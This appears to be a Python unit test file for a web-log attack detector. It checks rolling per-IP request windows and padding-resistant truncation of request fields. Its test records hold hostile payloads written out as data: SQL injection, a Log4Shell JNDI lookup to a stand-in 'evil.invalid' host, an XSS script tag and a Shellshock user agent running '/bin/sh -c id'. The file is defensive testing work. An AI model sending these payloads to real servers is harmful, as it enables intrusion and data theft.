"""Unit tests for rolling IP-window features and field-aware anti-padding formatting."""

from __future__ import annotations

from tokenizers import Tokenizer
from tokenizers.models import WordLevel
from tokenizers.pre_tokenizers import ByteLevel

from log_ai.features import (
    TRUNC_MARKER,
    FieldBudget,
    RollingWindowTracker,
    WindowFeatures,
    format_model_input,
)
from log_ai.parser import parse_access_line
from log_ai.site_profile import SiteProfile


def _make_record(
    *,
    ip: str = "192.0.2.10",
    ts: str = "20/Nov/2026:00:44:05 +0100",
    method: str = "GET",
    target: str = "/",
    status: int = 200,
    ua: str = "Mozilla/5.0",
    line_truncated: bool = False,
):
    line = f'{ip} - - [{ts}] "{method} {target} HTTP/1.1" {status} 150 "-" "{ua}"'
    return parse_access_line(line, profile=SiteProfile(), line_truncated=line_truncated)


def test_rolling_window_tracks_reqs_errors_auth_and_expiry() -> None:
    tracker = RollingWindowTracker(window_seconds=60.0, profile=SiteProfile())

    w1 = tracker.observe(_make_record(ts="20/Nov/2026:00:44:00 +0100", target="/rss/login", status=401))
    assert w1 == WindowFeatures(reqs=1, err_rate=1.0, auth_err=1, uniq_paths=1)

    w2 = tracker.observe(_make_record(ts="20/Nov/2026:00:44:10 +0100", target="/webdav/", status=403))
    assert w2 == WindowFeatures(reqs=2, err_rate=1.0, auth_err=2, uniq_paths=2)

    # Benign /images/ 403 should count as an HTTP error but NOT as auth_err
    w3 = tracker.observe(_make_record(ts="20/Nov/2026:00:44:20 +0100", target="/images/", status=403))
    assert w3 == WindowFeatures(reqs=3, err_rate=1.0, auth_err=2, uniq_paths=3)

    # After 60s, earlier events expire cleanly
    w4 = tracker.observe(_make_record(ts="20/Nov/2026:00:45:30 +0100", target="/blog/", status=200))
    assert w4 == WindowFeatures(reqs=1, err_rate=0.0, auth_err=0, uniq_paths=1)


def test_rolling_window_evicts_lru_ips_and_roundtrips_state() -> None:
    tracker = RollingWindowTracker(window_seconds=60.0, max_tracked_ips=2)
    tracker.observe(_make_record(ip="192.0.2.1", target="/a", status=404))
    tracker.observe(_make_record(ip="192.0.2.2", target="/b", status=404))
    tracker.observe(_make_record(ip="192.0.2.3", target="/c", status=404))
    # First IP evicted
    exported = tracker.export_recent(min_timestamp=0.0)
    assert {row[0] for row in exported} == {"192.0.2.2", "192.0.2.3"}

    restored = RollingWindowTracker(window_seconds=60.0)
    restored.load_recent(exported)
    w = restored.observe(_make_record(ip="192.0.2.2", ts="20/Nov/2026:00:44:10 +0100", target="/d", status=404))
    assert w.reqs == 2
    assert w.uniq_paths == 2


def test_adversarial_padding_padded_path_preserves_query_and_ua() -> None:
    long_path = "/blog/" + ("a" * 2000)
    malicious_query = "id=1'+UNION+SELECT+1,password+FROM+users--"
    malicious_ua = "${jndi:ldap://evil.invalid/exploit}"
    rec = _make_record(target=f"{long_path}?{malicious_query}", ua=malicious_ua, status=200)

    formatted = format_model_input(rec, WindowFeatures(1, 0.0, 0, 1))

    # Fixed prefix comes first with original lengths and trunc=1
    assert formatted.startswith("[WIN reqs=1/60s err_rate=0.00 auth_err=0 uniq_paths=1]")
    assert f"path_len={len(long_path)}" in formatted
    assert f"query_len={len(malicious_query)}" in formatted
    assert f"ua_len={len(malicious_ua)}" in formatted
    assert "trunc=1" in formatted
    # Query and UA are completely unstarved despite 2000-char PATH
    assert f"QUERY={malicious_query}" in formatted
    assert f"UA={malicious_ua}" in formatted
    assert TRUNC_MARKER in formatted


def test_adversarial_padding_preserves_head_and_tail_in_query_and_ua() -> None:
    padded_query = "benign=" + ("x" * 1000) + "&x='><script>alert(1)</script>"
    padded_ua = "Mozilla/5.0 " + ("B" * 800) + " () { :; }; /bin/sh -c id"
    rec = _make_record(target=f"/search?{padded_query}", ua=padded_ua, status=200)

    formatted = format_model_input(rec, WindowFeatures(1, 0.0, 0, 1))
    assert "trunc=1" in formatted
    # Both head and malicious tail survive for QUERY and UA
    assert "QUERY=benign=" in formatted
    assert "<script>alert(1)</script>" in formatted
    assert "UA=Mozilla/5.0" in formatted
    assert "() { :; }; /bin/sh -c id" in formatted


def test_adversarial_middle_padding_sets_mid_sig() -> None:
    middle_sqli = "a=" + ("p" * 600) + "&q=1+UNION+SELECT+1,2,3&z=" + ("q" * 600)
    rec = _make_record(target=f"/?{middle_sqli}", status=200)
    formatted = format_model_input(rec, WindowFeatures(1, 0.0, 0, 1))
    assert "trunc=1" in formatted
    assert "mid_sig=1" in formatted


def test_oversized_line_flag_propagates_to_trunc_meta() -> None:
    rec = _make_record(target="/short", line_truncated=True)
    formatted = format_model_input(rec, WindowFeatures(1, 0.0, 0, 1))
    assert "trunc=1" in formatted


def test_exact_token_budgeting_caps_pathological_symbols_under_256_tokens() -> None:
    # Build a deterministic offline character/piece tokenizer via HuggingFace `tokenizers`
    vocab = {"[UNK]": 0}
    for code in range(32, 127):
        vocab[chr(code)] = len(vocab)
    tok = Tokenizer(WordLevel(vocab=vocab, unk_token="[UNK]"))
    tok.pre_tokenizer = ByteLevel(add_prefix_space=False)

    # Pathological punctuation-heavy path + query + UA (hundreds of tokens each)
    rec = _make_record(
        target="/" + ("%2e/" * 150) + "?" + ("a=1&" * 150) + "z=UNION+SELECT",
        ua="() { :; }; " + ("X/" * 120) + "jndi:ldap://example.invalid",
        status=400,
    )
    budget = FieldBudget(
        path_chars=300,
        query_chars=300,
        ua_chars=240,
        path_tokens=60,
        query_tokens=65,
        ua_tokens=50,
    )
    formatted = format_model_input(rec, WindowFeatures(5, 1.0, 0, 5), budget=budget, tokenizer=tok)

    total_tokens = len(tok.encode(formatted, add_special_tokens=False).ids)
    assert total_tokens <= 256
    assert "METHOD=GET" in formatted
    assert "UNION+SELECT" in formatted
    assert "jndi:ldap://example.invalid" in formatted
